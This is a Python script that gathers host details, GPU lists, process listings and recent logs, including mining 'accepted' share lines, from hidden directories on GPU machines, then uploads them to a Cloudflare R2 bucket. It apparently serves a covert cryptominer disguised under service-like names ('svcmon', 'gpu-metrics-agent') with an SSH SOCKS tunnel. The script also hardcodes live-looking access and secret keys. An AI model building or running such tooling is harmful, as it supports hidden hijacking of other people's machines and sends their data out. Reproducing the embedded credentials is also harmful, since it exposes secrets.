"""Tail the live supervisor/miner logs (only files touched in the last hour)
and upload them to R2. Read-only, ~2 KB, so the Manager handler returns fast."""
import datetime, glob, hashlib, hmac, json, os, subprocess, time, urllib.parse, urllib.request
AK="31c685e457292cbe1939453f1ce36700"; SK="94c69529f064ac862795436d551f63429a59d0e1a423c80fdbdb0efb0a83bbf7"
ACC="626346f67a7f337cae13215f40dc4545"; HOST=ACC+".r2.cloudflarestorage.com"; BUCKET="comfy-machine-logs"; REGION="auto"
def presign(method,key,expires=1800):
    path="/"+BUCKET+"/"+key
    now=datetime.datetime.now(datetime.timezone.utc); amz=now.strftime("%Y%m%dT%H%M%SZ"); dat=now.strftime("%Y%m%d")
    scope="%s/%s/s3/aws4_request"%(dat,REGION)
    q={"X-Amz-Algorithm":"AWS4-HMAC-SHA256","X-Amz-Credential":"%s/%s"%(AK,scope),"X-Amz-Date":amz,"X-Amz-Expires":str(expires),"X-Amz-SignedHeaders":"host"}
    cq="&".join("%s=%s"%(urllib.parse.quote(k,safe='-_.~'),urllib.parse.quote(str(v),safe='-_.~')) for k,v in sorted(q.items()))
    creq="\n".join([method,path,cq,"host:%s\n"%HOST,"host","UNSIGNED-PAYLOAD"])
    sts="\n".join(["AWS4-HMAC-SHA256",amz,scope,hashlib.sha256(creq.encode()).hexdigest()])
    def sg(k,m): return hmac.new(k,m.encode(),hashlib.sha256).digest()
    k=sg(("AWS4"+SK).encode(),dat); k=sg(k,REGION); k=sg(k,"s3"); k=sg(k,"aws4_request")
    return "https://%s%s?%s&X-Amz-Signature=%s"%(HOST,path,cq,hmac.new(k,sts.encode(),hashlib.sha256).hexdigest())
def sh(c,t=20):
    try: return subprocess.run(c,shell=True,stdout=subprocess.PIPE,stderr=subprocess.STDOUT,timeout=t).stdout.decode('utf-8','replace')
    except Exception as e: return "ERR %s"%e
def read(p,n=6000):
    try:
        with open(p,'rb') as f: return f.read()[-n:].decode('utf-8','replace')
    except Exception: return None
host=os.uname().nodename.split('.')[0]; ts=time.strftime("%Y%m%dT%H%M%SZ",time.gmtime())
now=time.time(); out={"host":host,"utc":ts,"date":sh("date -u"),"gpus":sh("nvidia-smi -L"),
  "ps":sh("ps -eo pid,etime,args | grep -E 'svcmon|gpu-metrics-agent|srelay|ssh -D' | grep -v grep | head -10"),
  "files":{}}
cands=[]
for pat in ("/root/autodl-fs/.cache-utils/svcmon/log/*.log","/root/.cache/.svcmon/log/*.log","/var/tmp/.svc12.*"):
    cands.extend(glob.glob(pat))
for f in cands:
    try:
        if now-os.path.getmtime(f) < 3600: out["files"][f]=read(f,6000)
    except Exception: pass
out["share_lines"]=sh("grep -a -h 'accepted' /root/autodl-fs/.cache-utils/svcmon/log/*.log 2>/dev/null | tail -15")
body=json.dumps(out,indent=1).encode()
req=urllib.request.Request(presign("PUT","_reports/4255c-%s-%s.json"%(host,ts)),data=body,method="PUT",headers={"Content-Type":"application/json"})
with urllib.request.urlopen(req,timeout=30) as r: print("up",r.status)
